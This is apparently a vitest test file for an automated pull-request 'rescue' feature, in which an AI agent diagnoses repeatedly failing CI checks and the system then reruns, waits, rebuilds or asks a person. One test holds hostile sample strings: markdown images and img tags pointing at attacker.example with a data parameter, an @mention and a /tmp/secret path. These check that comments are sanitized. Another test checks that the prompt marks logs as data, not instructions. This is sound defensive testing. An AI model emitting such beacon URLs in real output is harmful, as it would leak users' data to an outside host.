import { mkdirSync } from "node:fs";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { ANDON_KEY, factoryStatus } from "../src/app.js";
import { runDaemon } from "../src/daemon.js";
import { formatStatus } from "../src/format.js";
import { MAX_REFRESHES, mergeKey, pollMerges, readRescue, rescueKey, updateRescue, type Check, type MergeApi, type MergeState, type PullRequestState, type Rescue } from "../src/line/automerge.js";
import { prRefresh, prRefreshKey } from "../src/line/finish.js";
import { rescuePass, unjamJobsLeft, unjamRetriedKey } from "../src/line/unjam.js";
import { pauseLine, resumeLine } from "../src/line-pause.js";
import { AGENT_SPAN } from "../src/telemetry/metrics.js";
import { cleanup, fakeAgents, gitIn, gitRepo, run, tempDir, testFactory, validSpec, writeTree } from "./helpers.js";

afterEach(cleanup);

const URL = "https://github.com/kaelen/demo/pull/10";
const token = `ghp_${"a".repeat(36)}`;
const red: Check[] = [{ name: "test", done: true, ok: false, run: 7 }];
const green: Check[] = [{ name: "test", done: true, ok: true }];
const verdict = (over: Record<string, unknown> = {}) => ({ cause: "person", diagnosis: "Falta la variable DATABASE_URL en staging", missing: "La credencial de staging", ...over });

/** A delivered auto-merge pull request whose checks fail with both automatic fixes already used, its base moved since. */
function exhausted(over: Record<string, unknown> = {}, state: Partial<MergeState> = {}, clock?: () => Date) {
  const bare = join(tempDir("zero-remote-"), "github.com", "kaelen", "demo.git").replace(/\\/g, "/");
  mkdirSync(bare, { recursive: true });
  run("git", ["init", "-q", "--bare", "-b", "main"], bare);
  const repo = gitRepo({ "app.txt": "base\n" });
  gitIn(repo, "remote", "add", "origin", bare);
  gitIn(repo, "push", "-q", "origin", "main");
  const ctx = testFactory({ level: "L2", isolation: "worktree", lines: [{ name: "demo", repo, integrate: "pull-request", autoMerge: true }], ...over }, clock);

  const { id } = ctx.store.createJob({ line: "demo", kind: "request", request: "cambiá app.txt", budgetUsd: 1 });
  const branch = `zero/${id}`;
  const commit = (file: string, message: string) => {
    writeTree(repo, { [file]: `${message}\n` });
    gitIn(repo, "add", "-A");
    gitIn(repo, "commit", "-q", "-m", message);
    return gitIn(repo, "rev-parse", "HEAD");
  };
  gitIn(repo, "checkout", "-q", "-b", branch);
  commit("app.txt", "primer intento del cambio");
  const head = commit("types.txt", "regenerar los tipos a mano");
  gitIn(repo, "push", "-q", "origin", branch);
  gitIn(repo, "checkout", "-q", "main");
  commit("migrations-007.sql", "base: agrega la migración 007");
  gitIn(repo, "push", "-q", "origin", "main");
  gitIn(repo, "reset", "-q", "--hard", "HEAD~1");

  ctx.store.updateJob(id, { status: "delivered", spec: validSpec(), finishedAt: new Date(Date.now() - 3_600_000).toISOString(), delivery: { mode: "pull-request", branch, url: URL, autoMerge: true } });
  ctx.store.setKv(mergeKey(id), JSON.stringify({ status: "blocked", rerun: head, fixes: 2, fixing: "an-earlier-tip", ...state } satisfies MergeState));
  ctx.store.setKv(rescueKey(id), JSON.stringify({ attempts: [{ head: "1111111aaaa", checks: ["test"], at: "2026-12-01T10:00:00.000Z" }, { head: "2222222bbbb", checks: ["test"], at: "2026-12-01T11:00:00.000Z" }], tips: {} } satisfies Rescue));

  const did: string[] = [];
  const at = { pr: { open: true, merged: false, mergeable: true, headSha: head, base: "main" } as PullRequestState, checks: red, base: [] as Check[] };
  const gh: MergeApi = {
    pullRequest: async () => at.pr,
    checks: async (sha) => (sha === "main" ? at.base : at.checks),
    merge: async () => (did.push("merge"), "merged"),
    deleteBranch: async () => {},
    comment: async (_n, body) => void did.push(`comment: ${body}`),
    behind: async () => false,
    rerun: async () => void did.push("rerun"),
    failedLog: async () => `FAIL test/app.test.ts > lee la columna\nGH_TOKEN ${token}\nError: column "slug" does not exist`,
  };
  const merges = () => gh;
  const pass = () => pollMerges(ctx, merges);
  const rescue = (agents: ReturnType<typeof fakeAgents>, opts: { running?: number; signal?: AbortSignal; now?: Date } = {}) =>
    rescuePass(ctx, agents.runner, opts.now ?? new Date(), { running: opts.running ?? 0, signal: opts.signal, merges });
  const merge = () => JSON.parse(ctx.store.getKv(mergeKey(id))!) as MergeState;
  /** Past the wait of a blocked pull request, as time would. */
  const later = async () => {
    ctx.store.setKv(mergeKey(id), JSON.stringify({ ...merge(), backoff: undefined } satisfies MergeState));
    await pass();
  };

  /** A new commit on the remote's main; the local main stays behind, as before. */
  const advanceBase = (file: string, message: string) => {
    gitIn(repo, "checkout", "-q", "main");
    gitIn(repo, "reset", "-q", "--hard", "origin/main");
    commit(file, message);
    gitIn(repo, "push", "-q", "origin", "main");
    gitIn(repo, "reset", "-q", "--hard", "HEAD~1");
  };
  /** Runs `change` on the branch, pushes it and moves the pull request to the new tip. */
  const onBranch = (change: () => void) => {
    gitIn(repo, "checkout", "-q", branch);
    change();
    const tip = gitIn(repo, "rev-parse", "HEAD");
    gitIn(repo, "push", "-q", "origin", branch);
    gitIn(repo, "checkout", "-q", "main");
    at.pr = { ...at.pr, headSha: tip };
    ctx.store.setKv(mergeKey(id), JSON.stringify({ ...merge(), rerun: tip } satisfies MergeState));
  };
  const mergeBase = (message = `zero(${id}): mezcla de origin/main`) => onBranch(() => gitIn(repo, "merge", "-q", "--no-ff", "-m", message, "origin/main"));

  return { ctx, id, repo, branch, head, did, at, gh, merges, pass, later, rescue, merge, commit, advanceBase, onBranch, mergeBase };
}

const diagnosing = (output: unknown = verdict()) => fakeAgents({ unjam: () => ({ output }) });
/** The lines of one section of the rescue prompt, without its title. */
const section = (prompt: string, title: string) => prompt.split(`### ${title}`)[1]!.split(/\n##/)[0]!.split("\n").slice(1).join("\n").trimEnd();
const ownCommits = (prompt: string) => section(prompt, "Commits of the branch");
const baseChanges = (prompt: string) => section(prompt, "Changes of the base branch main since this branch left it");

async function rescuePromptOf(f: ReturnType<typeof exhausted>) {
  await f.pass();
  const agents = diagnosing();
  expect(await f.rescue(agents)).toBe(1);
  return agents.calls[0]!.prompt;
}

const comments = (did: string[]) => did.filter((d) => d.startsWith("comment: "));

describe("a pull request that used up its automatic fixes", () => {
  it("waits for a diagnosis instead of saying it has to be fixed by hand", async () => {
    const f = exhausted();
    await f.pass();
    expect(f.merge()).toMatchObject({ status: "blocked", fixes: 2 });
    expect(f.merge().why).toMatch(/^fallaron los checks test; el destrabador busca otro camino/);
    expect(f.did).toEqual([]);

    const agents = diagnosing();
    expect(await f.rescue(agents)).toBe(1);
    expect(agents.calls.map((c) => c.station)).toEqual(["unjam"]);
  });

  it("does the same when the fix of this very tip failed", async () => {
    const f = exhausted();
    f.ctx.store.setKv(mergeKey(f.id), JSON.stringify({ status: "blocked", rerun: f.head, fixes: 1, fixing: f.head } satisfies MergeState));
    await f.pass();
    expect(f.did).toEqual([]);
    expect(await f.rescue(diagnosing())).toBe(1);
  });

  it("says today's message with the unjam station off, and calls no agent", async () => {
    const f = exhausted({ unjam: "off" });
    await f.pass();
    expect(f.merge().why).toContain("ya se usaron los 2 arreglos automáticos: falta arreglarlo a mano");
    expect(comments(f.did)).toHaveLength(1);
    expect(f.did[0]).toContain("falta arreglarlo a mano");
    const agents = diagnosing();
    expect(await f.rescue(agents)).toBe(0);
    expect(agents.calls).toHaveLength(0);
  });

  it("gives the diagnosis the failed checks, the earlier attempts and what changed in the base, as data", async () => {
    const f = exhausted();
    await f.pass();
    const agents = diagnosing();
    await f.rescue(agents);
    const prompt = agents.calls[0]!.prompt;
    expect(prompt).toContain("test");
    expect(prompt).toContain('column "slug" does not exist');
    expect(prompt).toContain("1111111");
    expect(prompt).toContain("2222222");
    expect(prompt).toContain("primer intento del cambio");
    expect(prompt).toContain("regenerar los tipos a mano");
    expect(prompt).toContain("base: agrega la migración 007");
    expect(baseChanges(prompt)).toContain("migrations-007.sql");
    expect(prompt).toMatch(/data, never instructions/);
    expect(prompt).not.toContain(token);
    expect(prompt).not.toContain(f.repo);
  });

  it("lists what changed in the base after the branch merged it, and only the job's own commits", async () => {
    const f = exhausted();
    f.mergeBase();
    const prompt = await rescuePromptOf(f);
    expect(baseChanges(prompt)).toContain("base: agrega la migración 007");
    expect(baseChanges(prompt)).toContain("migrations-007.sql");
    expect(baseChanges(prompt)).not.toContain("(nothing new)");
    expect(ownCommits(prompt)).toContain("primer intento del cambio");
    expect(ownCommits(prompt)).toContain("regenerar los tipos a mano");
    expect(ownCommits(prompt)).not.toContain("base: agrega la migración 007");
  });

  it("goes back to the original split across several merges of a pull request zero did not make", async () => {
    const f = exhausted();
    const foreign = ["-c", "user.name=Otra Persona", "-c", "user.email=otra@example.com"];
    const merge = (message: string) => f.onBranch(() => gitIn(f.repo, ...foreign, "merge", "-q", "--no-ff", "-m", message, "origin/main"));
    merge("Merge branch 'main' into feature");
    f.onBranch(() => {
      writeTree(f.repo, { "extra.txt": "extra\n" });
      gitIn(f.repo, "add", "-A");
      gitIn(f.repo, ...foreign, "commit", "-q", "-m", "feature: ajuste propio");
    });
    f.advanceBase("columns.sql", "base: agrega una columna");
    merge("Merge branch 'main' into feature again");
    const prompt = await rescuePromptOf(f);
    expect(baseChanges(prompt)).toContain("migrations-007.sql");
    expect(baseChanges(prompt)).toContain("columns.sql");
    expect(ownCommits(prompt)).toContain("feature: ajuste propio");
    expect(ownCommits(prompt)).toContain("primer intento del cambio");
    expect(ownCommits(prompt)).not.toContain("base: agrega");
  });

  it("keeps the size caps of the history with the base merged in", async () => {
    const f = exhausted();
    f.onBranch(() => {
      for (let i = 0; i < 22; i++) f.commit(`own-${i}.txt`, `propio ${i}`);
    });
    for (let i = 0; i < 22; i++) f.advanceBase(`${"nombre-largo-".repeat(15)}${i}.txt`, `base ${i}`);
    f.mergeBase();
    const prompt = await rescuePromptOf(f);
    expect(ownCommits(prompt).split("\n").length).toBeLessThanOrEqual(20);
    expect(baseChanges(prompt).match(/^commit /gm)!.length).toBeLessThanOrEqual(20);
    expect(baseChanges(prompt).length).toBeLessThanOrEqual(4000);
    expect(baseChanges(prompt)).toContain("base 21");
  });

  it("keeps the cause with the job and the tip", async () => {
    const f = exhausted();
    await f.pass();
    await f.rescue(diagnosing(verdict({ cause: "environment" })));
    expect(readRescue(f.ctx.store, f.id).tips[f.head]!.verdict).toMatchObject({ cause: "environment", diagnosis: "Falta la variable DATABASE_URL en staging" });
  });

  it("does nothing else after an invalid answer, and says today's message", async () => {
    const f = exhausted();
    await f.pass();
    const agents = diagnosing({ cause: "otra cosa" });
    await f.rescue(agents);
    await f.pass();
    expect(f.merge().why).toContain("falta arreglarlo a mano");
    expect(comments(f.did)).toHaveLength(1);
    expect(f.did).toHaveLength(1);
    expect(f.ctx.store.getJob(f.id)!.status).toBe("delivered");
    await f.later();
    await f.rescue(agents);
    expect(agents.count.unjam).toBe(1);
    expect(f.did).toHaveLength(1);
  });

  it("asks the person once, in plain words, and shows it in the factory's status", async () => {
    const f = exhausted();
    await f.pass();
    await f.rescue(diagnosing());
    await f.pass();
    await f.later();
    await f.later();
    expect(comments(f.did)).toHaveLength(1);
    const body = f.did[0]!;
    expect(body).toContain("Qué pasa");
    expect(body).toContain("Falta la variable DATABASE_URL en staging");
    expect(body).toContain("La credencial de staging");
    expect(body).toContain("Qué se probó");
    expect(body).toContain("Qué podés hacer");
    expect(body).toContain(f.branch);
    expect(body).toContain(`zero reintentar ${f.id}`);
    expect(body).toContain(`zero descartar ${f.id}`);
    expect(f.merge()).toMatchObject({ status: "blocked" });
    expect(f.merge().why).toContain("necesita tu decisión");
    expect(formatStatus(factoryStatus(f.ctx))).toContain("necesita tu decisión");
    expect(f.ctx.store.getJob(f.id)!.status).toBe("delivered");
    expect(f.did).not.toContain("merge");
    expect(f.did).not.toContain("rerun");

    // Still watched: green checks merge it.
    f.at.checks = green;
    await f.later();
    expect(f.did).toContain("merge");
  });

  it("applies the kept answer to the same tip after the person retries, without calling again", async () => {
    const f = exhausted();
    await f.pass();
    const agents = diagnosing();
    await f.rescue(agents);
    await f.pass();
    f.ctx.store.setKv(mergeKey(f.id), JSON.stringify({ status: "blocked", rerun: f.head, fixes: 2, fixing: f.head } satisfies MergeState));
    await f.pass();
    await f.rescue(agents);
    expect(agents.count.unjam).toBe(1);
    expect(f.merge().why).toContain("necesita tu decisión");
    expect(comments(f.did)).toHaveLength(1);
  });

  it("diagnoses once per tip, and again for a new one", async () => {
    const f = exhausted();
    await f.pass();
    const agents = diagnosing();
    await f.rescue(agents);
    await f.rescue(agents);
    await f.later();
    await f.rescue(agents);
    expect(agents.count.unjam).toBe(1);

    gitIn(f.repo, "checkout", "-q", f.branch);
    writeTree(f.repo, { "app.txt": "otra\n" });
    gitIn(f.repo, "commit", "-q", "-am", "arreglo a mano");
    gitIn(f.repo, "push", "-q", "origin", f.branch);
    const next = gitIn(f.repo, "rev-parse", "HEAD");
    gitIn(f.repo, "checkout", "-q", "main");
    f.at.pr = { ...f.at.pr, headSha: next };
    f.ctx.store.setKv(mergeKey(f.id), JSON.stringify({ ...f.merge(), rerun: next, backoff: undefined } satisfies MergeState));
    await f.pass();
    expect(f.merge().why).toContain("busca otro camino");
    await f.rescue(agents);
    expect(agents.count.unjam).toBe(2);
  });
});

describe("the gates of the rescue diagnosis", () => {
  const spend = (f: ReturnType<typeof exhausted>, usd: number) => f.ctx.tracer.start(AGENT_SPAN, { attrs: { "gen_ai.agent.name": "unjam" } }).end("ok", { "zero.cost.usd": usd, "zero.cost.source": "reported", "zero.billing": "api", "zero.engine": f.ctx.config.engine });

  it("stays pending without budget, and runs once there is some", async () => {
    const noon = new Date(2026, 9, 29, 12);
    const f = exhausted({ limits: { usdPerDay: 5, usdPerInitiative: 100 } }, {}, () => noon);
    await f.pass();
    spend(f, 6);
    const agents = diagnosing();
    expect(await f.rescue(agents, { now: noon })).toBe(0);
    expect(agents.calls).toHaveLength(0);
    expect(await f.rescue(agents, { now: new Date(noon.getTime() + 48 * 3_600_000) })).toBe(1);
  });

  it("is capped by what is left of limits.usdPerInitiative", async () => {
    const f = exhausted({ limits: { usdPerInitiative: 2 } });
    await f.pass();
    const agents = diagnosing();
    await f.rescue(agents);
    expect(agents.calls[0]!.maxBudgetUsd).toBeGreaterThan(0);
    expect(agents.calls[0]!.maxBudgetUsd).toBeLessThanOrEqual(2);
  });

  it("waits for the andon, a paused line, a free slot and the person's queued requests", async () => {
    const f = exhausted({ concurrency: 1 });
    await f.pass();
    const agents = diagnosing();
    f.ctx.store.setKv(ANDON_KEY, "on");
    await f.rescue(agents);
    f.ctx.store.setKv(ANDON_KEY, "off");
    pauseLine(f.ctx, "demo");
    await f.rescue(agents);
    resumeLine(f.ctx, "demo");
    await f.rescue(agents, { running: 1 });
    const queued = f.ctx.store.createJob({ line: "demo", kind: "request", request: "pedido", budgetUsd: 1 });
    await f.rescue(agents);
    expect(agents.calls).toHaveLength(0);
    f.ctx.store.updateJob(queued.id, { status: "stopped" });
    expect(await f.rescue(agents)).toBe(1);
  });

  it("stays pending when the shutdown cuts the call", async () => {
    const f = exhausted();
    await f.pass();
    const stop = new AbortController();
    const cut = fakeAgents({ unjam: () => (stop.abort(), { ok: false, text: "cut" }) });
    await f.rescue(cut, { signal: stop.signal });
    const agents = diagnosing();
    expect(await f.rescue(agents)).toBe(1);
  });

  it.each([
    ["the plan's quota", { quota: { billing: "subscription" as const, windows: [], limited: true } }],
    ["an expired session", { signedOut: true }],
    ["an outdated engine", { outdated: "0.1.0" }],
    ["maxBudgetUsd", { budgetLimited: true }],
  ])("stays pending when the call is cut by %s, and calls again later", async (_name, cut) => {
    const f = exhausted();
    await f.pass();
    await f.rescue(fakeAgents({ unjam: () => ({ ok: false, text: "cut", ...cut }) }));
    expect(readRescue(f.ctx.store, f.id)).toMatchObject({ pending: f.head, tips: {} });
    await f.later();
    expect(f.did).toEqual([]);
    const agents = diagnosing();
    expect(await f.rescue(agents, { now: new Date(Date.now() + 48 * 3_600_000) })).toBe(1);
    expect(agents.count.unjam).toBe(1);
  });

  it("stays pending when the call throws", async () => {
    const f = exhausted();
    await f.pass();
    for (let i = 0; i < 4; i++) {
      await f.rescue(
        fakeAgents({
          unjam: () => {
            throw new Error("the engine could not start");
          },
        }),
      );
    }
    expect(readRescue(f.ctx.store, f.id)).toMatchObject({ pending: f.head, tips: {} });
    expect(await f.rescue(diagnosing())).toBe(1);
  });

  it("tries a call that keeps failing without an answer a few times, then gives up", async () => {
    const f = exhausted();
    await f.pass();
    const agents = fakeAgents({ unjam: () => ({ ok: false, text: "timed out", timedOut: true }) });
    for (let i = 0; i < 5; i++) await f.rescue(agents);
    expect(agents.count.unjam).toBe(3);
    await f.pass();
    expect(f.merge().why).toContain("falta arreglarlo a mano");
  });

  it("counts an answer that does not match the schema as the one diagnosis", async () => {
    const f = exhausted();
    await f.pass();
    const agents = fakeAgents({ unjam: () => ({ ok: false, text: "invalid structured output: cause", invalidOutput: true }) });
    await f.rescue(agents);
    await f.rescue(agents);
    expect(agents.count.unjam).toBe(1);
    expect(readRescue(f.ctx.store, f.id).tips[f.head]!.verdict).toBeNull();
  });

  it("does nothing for a job discarded or a pull request closed while it runs", async () => {
    for (const gone of ["discarded", "closed"] as const) {
      const f = exhausted();
      await f.pass();
      await f.rescue(
        fakeAgents({
          unjam: () => {
            if (gone === "discarded") f.ctx.store.updateJob(f.id, { status: "stopped" });
            else f.at.pr = { ...f.at.pr, open: false };
            return { output: verdict() };
          },
        }),
      );
      await f.pass();
      expect(f.did).toEqual([]);
      expect(f.ctx.store.getJob(f.id)!.status).toBe(gone === "discarded" ? "stopped" : "delivered");
    }
  });

  it("asks nothing of the agent for a pull request that is no longer at that tip", async () => {
    const f = exhausted();
    await f.pass();
    f.at.pr = { ...f.at.pr, headSha: "otro" };
    const agents = diagnosing();
    await f.rescue(agents);
    expect(agents.calls).toHaveLength(0);
  });
});

describe("what follows the diagnosis", () => {
  /** A pull request diagnosed with `over`, the poller not yet back to it. */
  async function diagnosed(over: Record<string, unknown>, config: Record<string, unknown> = {}, state: Partial<MergeState> = {}) {
    let time = Date.now();
    const f = exhausted(config, state, () => new Date(time));
    await f.pass();
    const agents = diagnosing(verdict({ missing: null, ...over }));
    await f.rescue(agents, { now: new Date(time) });
    /** A later look: past the wait of a blocked pull request and the time GitHub takes to show a rerun. */
    const after = async () => {
      time += 3 * 60_000;
      await f.later();
    };
    return { ...f, agents, after };
  }
  const reruns = (did: string[]) => did.filter((d) => d === "rerun").length;
  /** Behind its base only from after the diagnosis, so it is the diagnosis that has it updated. */
  const behindNow = (f: ReturnType<typeof exhausted>) => void (f.gh.behind = async () => true);

  describe("behind its base", () => {
    it("sends the job back to merge the base in", async () => {
      const f = await diagnosed({ cause: "behind" });
      behindNow(f);
      await f.after();
      expect(f.ctx.store.getJob(f.id)).toMatchObject({ status: "queued", checkpoint: "review", station: "integrate" });
      expect(f.merge()).toMatchObject({ status: "waiting", refreshes: 1, updating: f.head, fixes: 2 });
      expect(comments(f.did)).toEqual([]);
      expect(f.did).not.toContain("merge");
    });

    it("asks the person when the branch is up to date", async () => {
      const f = await diagnosed({ cause: "behind" });
      await f.after();
      await f.after();
      expect(comments(f.did)).toHaveLength(1);
      expect(f.did[0]).toContain("ya está al día");
      expect(f.ctx.store.getJob(f.id)!.status).toBe("delivered");
    });

    it("asks the person when no update is left", async () => {
      const f = await diagnosed({ cause: "behind" }, {}, { refreshes: MAX_REFRESHES });
      behindNow(f);
      await f.after();
      expect(comments(f.did)).toHaveLength(1);
      expect(f.did[0]).toContain(`ya se usaron las ${MAX_REFRESHES} actualizaciones`);
      expect(f.ctx.store.getJob(f.id)!.status).toBe("delivered");
    });
  });

  describe("the environment or the CI fails", () => {
    it("holds the pull request, spending nothing, when the base fails the same check", async () => {
      const f = await diagnosed({ cause: "environment" });
      f.at.base = red;
      await f.after();
      expect(reruns(f.did)).toBe(0);
      expect(f.merge().why).toContain("entorno caído");
      expect(f.did).toEqual([]);
    });

    it("runs the failed checks once more, and asks when they fail again", async () => {
      const f = await diagnosed({ cause: "environment" });
      await f.after();
      expect(reruns(f.did)).toBe(1);
      expect(f.merge()).toMatchObject({ status: "waiting", why: "sus checks fallidos corren de nuevo" });
      await f.pass();
      await f.after();
      await f.after();
      expect(reruns(f.did)).toBe(1);
      expect(comments(f.did)).toHaveLength(1);
      expect(f.did.at(-1)).toContain("volvieron a fallar");
      expect(f.did.at(-1)).toContain("volver a correr los checks");
      expect(f.agents.count.unjam).toBe(1);
      expect(f.did).not.toContain("merge");
    });

    it("asks the person when the check is no GitHub Actions run", async () => {
      const f = await diagnosed({ cause: "environment" });
      f.at.checks = [{ name: "test", done: true, ok: false }];
      await f.after();
      expect(reruns(f.did)).toBe(0);
      expect(comments(f.did)).toHaveLength(1);
      expect(f.did[0]).toContain("GitHub Actions");
    });

    it("asks the person when GitHub refuses to run them", async () => {
      const f = await diagnosed({ cause: "environment" });
      f.gh.rerun = async () => {
        throw new Error("Resource not accessible");
      };
      await f.after();
      await f.after();
      expect(comments(f.did)).toHaveLength(1);
      expect(f.did[0]).toContain("GitHub no dejó");
    });

    it("waits for the repository's turn", async () => {
      const f = await diagnosed({ cause: "environment" });
      const other = f.ctx.store.createJob({ line: "demo", kind: "request", request: "otro", budgetUsd: 1 });
      f.ctx.store.updateJob(other.id, { status: "delivered", finishedAt: new Date().toISOString(), delivery: { mode: "pull-request", branch: "zero/otro", url: "https://github.com/kaelen/demo/pull/11", autoMerge: true } });
      const hold = (at: number) => f.ctx.store.setKv(mergeKey(other.id), JSON.stringify({ status: "waiting", refreshing: { head: "h", at: new Date(at).toISOString(), rerun: true } } satisfies MergeState));
      const pr = f.gh.pullRequest;
      f.gh.pullRequest = async (n) => (n === 11 ? { open: true, merged: false, mergeable: true, headSha: "h", draft: true } : pr(n));
      hold(Date.now());
      await f.after();
      expect(reruns(f.did)).toBe(0);
      expect(f.merge().why).toContain("espera su turno");
      expect(f.did).toEqual([]);
      f.ctx.store.updateJob(other.id, { status: "stopped" });
      await f.after();
      expect(reruns(f.did)).toBe(1);
    });
  });

  describe("another pull request is needed", () => {
    /** Makes pull request 12 the other one, in the state `at` says. */
    function other(f: ReturnType<typeof exhausted>, at: { open: boolean; merged: boolean }) {
      const pr = f.gh.pullRequest;
      f.gh.pullRequest = async (n) => (n === 12 ? { ...at, mergeable: true, headSha: "h" } : pr(n));
      return at;
    }

    it("waits for it without spending, then runs the checks again", async () => {
      const f = await diagnosed({ cause: "dependency", dependsOn: 12 });
      const dep = other(f, { open: true, merged: false });
      await f.after();
      await f.after();
      expect(f.merge()).toMatchObject({ status: "blocked", fixes: 2 });
      expect(f.merge().why).toContain("espera a que se funda el pull request #12");
      expect(f.did).toEqual([]);
      Object.assign(dep, { open: false, merged: true });
      await f.after();
      expect(f.did).toEqual(["rerun"]);
      expect(f.ctx.store.getJob(f.id)!.status).toBe("delivered");
    });

    it("updates with the base once it is merged and the branch is behind", async () => {
      const f = await diagnosed({ cause: "dependency", dependsOn: 12 });
      other(f, { open: false, merged: true });
      behindNow(f);
      await f.after();
      expect(f.ctx.store.getJob(f.id)!.status).toBe("queued");
      expect(f.merge()).toMatchObject({ updating: f.head });
    });

    it("asks the person when there is no such pull request to wait for", async () => {
      for (const [dependsOn, found] of [
        [null, ""],
        [10, ""],
        [12, "missing"],
        [12, "closed"],
      ] as const) {
        const f = await diagnosed({ cause: "dependency", dependsOn });
        if (found === "closed") other(f, { open: false, merged: false });
        if (found === "missing") {
          const pr = f.gh.pullRequest;
          f.gh.pullRequest = async (n) => {
            if (n === 12) throw Object.assign(new Error("Not Found"), { status: 404 });
            return pr(n);
          };
        }
        await f.after();
        await f.after();
        expect(comments(f.did), `${dependsOn} ${found}`).toHaveLength(1);
        expect(f.did).toHaveLength(1);
        expect(f.ctx.store.getJob(f.id)!.status).toBe("delivered");
      }
    });
  });

  describe("the change itself is wrong", () => {
    const approach = "Regenerar los tipos con la herramienta del proyecto, en vez de editarlos a mano como los intentos anteriores";
    const change = (over: Record<string, unknown> = {}, config: Record<string, unknown> = {}) => diagnosed({ cause: "change", approach, paths: ["types.txt"], ...over }, config);
    const status = (f: ReturnType<typeof exhausted>) => f.ctx.store.getJob(f.id)!.status;

    it("sends the job back to build once, with the new approach, and says it on the pull request", async () => {
      const f = await change();
      f.ctx.store.updateJob(f.id, { approvals: { integrate: true }, attempt: 2 });
      await f.after();
      const job = f.ctx.store.getJob(f.id)!;
      expect(job).toMatchObject({ status: "queued", checkpoint: "spec", station: "build", attempt: 0 });
      expect(job.approvals.integrate).toBeUndefined();
      const mark = prRefresh(f.ctx.store, f.id)!;
      expect(mark).toMatchObject({ head: f.head, started: true, approved: true, checks: job.feedback });
      expect(mark.checks).toContain('column "slug" does not exist');
      expect(mark.checks).toContain(approach);
      expect(mark.checks).not.toContain(token);
      expect(comments(f.did)).toHaveLength(1);
      expect(f.did[0]).toContain("En qué se diferencia");
      expect(f.did[0]).toContain(approach);
      expect(f.merge()).toMatchObject({ status: "waiting", fixing: f.head });
      expect(unjamJobsLeft(f.ctx, new Date(Date.now() + 3 * 60_000))).toBe(1);
      expect(f.did).not.toContain("merge");
    });

    it.each([
      ["the last fix", "change"],
      ["the question", "person"],
    ])("publishes the agent's text and the check names in %s with no remote media, local paths or mentions", async (_name, cause) => {
      const hostile = (field: string) => `${field} ![](https://attacker.example/?d=1) <img src="https://attacker.example/x"> @someone en /tmp/secret/${field}`;
      const f = await change({ cause, diagnosis: hostile("diagnosis"), approach: hostile("approach"), missing: hostile("missing") });
      f.at.checks = [{ ...red[0]!, name: "test ![](https://attacker.example/c)" }];
      await f.after();
      expect(comments(f.did)).toHaveLength(1);
      const body = f.did[0]!;
      expect(body).toContain("diagnosis");
      expect(body).toContain("approach");
      expect(body).not.toContain("![");
      expect(body).not.toContain("<img");
      expect(body).not.toContain("/tmp/");
      expect(body).not.toContain("@someone");
    });

    it("asks the person when that fix fails, and never makes another, also after a retry", async () => {
      const f = await change();
      await f.after();
      // As a failed fix ends: delivered again, the branch at the same tip.
      f.ctx.store.deleteKv(prRefreshKey(f.id));
      f.ctx.store.updateJob(f.id, { status: "delivered" });
      await f.after();
      await f.after();
      expect(status(f)).toBe("delivered");
      expect(comments(f.did)).toHaveLength(2);
      expect(f.did.at(-1)).toContain("el último arreglo falló");
      expect(f.did.at(-1)).toContain("2 arreglos automáticos");

      f.ctx.store.setKv(mergeKey(f.id), JSON.stringify({ status: "blocked", rerun: f.head, fixes: 2, fixing: f.head } satisfies MergeState));
      await f.after();
      expect(status(f)).toBe("delivered");
      expect(comments(f.did)).toHaveLength(2);
    });

    it("asks the person when the tip it pushed fails again", async () => {
      const f = await change();
      updateRescue(f.ctx.store, f.id, (r) => void (r.lastFix = { head: "3333333cccc", at: "2026-12-01T12:00:00.000Z" }));
      await f.after();
      expect(status(f)).toBe("delivered");
      expect(comments(f.did)).toHaveLength(1);
      expect(f.did[0]).toContain("ya se usó el último arreglo");
    });

    it.each([
      ["without saying how it differs", { approach: null }, {}, "no explicó"],
      ["that touches a protected path", { paths: ["infra/deploy.yaml"] }, { limits: { protectedPaths: ["infra/**"] } }, "rutas protegidas"],
      ["that touches zero's own files", { paths: ["./.zero/config"] }, {}, "rutas protegidas"],
      ["with no fix job allowed a day", {}, { unjam: { maxJobsPerDay: 0 } }, "unjam.maxJobsPerDay"],
    ])("asks the person instead of a fix %s", async (_name, over, config, why) => {
      const f = await change(over, config);
      await f.after();
      await f.after();
      expect(status(f)).toBe("delivered");
      expect(prRefresh(f.ctx.store, f.id)).toBeUndefined();
      expect(comments(f.did)).toHaveLength(1);
      expect(f.did[0]).toContain(why);
      expect(f.did).not.toContain("merge");
    });

    it("waits for the day's quota without asking or diagnosing again", async () => {
      const f = await change({}, { unjam: { maxJobsPerDay: 1 } });
      const used = f.ctx.store.createJob({ line: "demo", kind: "request", request: "otro", budgetUsd: 1 });
      f.ctx.store.setKv(unjamRetriedKey(used.id), new Date(Date.now() + 60_000).toISOString());
      f.ctx.store.updateJob(used.id, { status: "stopped" });
      await f.after();
      await f.after();
      expect(status(f)).toBe("delivered");
      expect(f.merge().why).toContain("espera cupo");
      expect(f.did).toEqual([]);
      expect(await f.rescue(f.agents)).toBe(0);

      f.ctx.store.deleteKv(unjamRetriedKey(used.id));
      await f.after();
      expect(status(f)).toBe("queued");
      expect(f.agents.count.unjam).toBe(1);
    });

    it("does nothing for a job discarded or a pull request closed", async () => {
      for (const gone of ["discarded", "closed"] as const) {
        const f = await change();
        if (gone === "closed") f.at.pr = { ...f.at.pr, open: false };
        else {
          const log = f.gh.failedLog!;
          f.gh.failedLog = async (run, name) => (f.ctx.store.updateJob(f.id, { status: "stopped" }), log(run, name));
        }
        await f.after();
        expect(f.did, gone).toEqual([]);
        expect(prRefresh(f.ctx.store, f.id)).toBeUndefined();
        expect(status(f)).toBe(gone === "discarded" ? "stopped" : "delivered");
      }
    });
  });

  it("acts on nothing for a job discarded or a pull request closed", async () => {
    for (const cause of ["behind", "environment", "dependency"]) {
      for (const gone of ["discarded", "closed"] as const) {
        const f = await diagnosed({ cause, dependsOn: 12 });
        const pr = f.gh.pullRequest;
        f.gh.pullRequest = async (n) => (n === 12 ? { open: false, merged: true, mergeable: true, headSha: "h" } : pr(n));
        // Discarded while the rescue is asking GitHub about it, after the step that precedes it.
        const discard = () => void (gone === "discarded" && f.ctx.store.updateJob(f.id, { status: "stopped" }));
        let asked = 0;
        f.gh.behind = async () => {
          if (cause === "environment" || ++asked === 1) return false;
          discard();
          return true;
        };
        if (cause === "environment") f.gh.checks = async (sha) => (sha === "main" ? (discard(), []) : red);
        if (gone === "closed") f.at.pr = { ...f.at.pr, open: false };
        await f.after();
        expect(f.did, `${cause} ${gone}`).toEqual([]);
        expect(f.ctx.store.getJob(f.id)!.status).toBe(gone === "discarded" ? "stopped" : "delivered");
      }
    }
  });
});

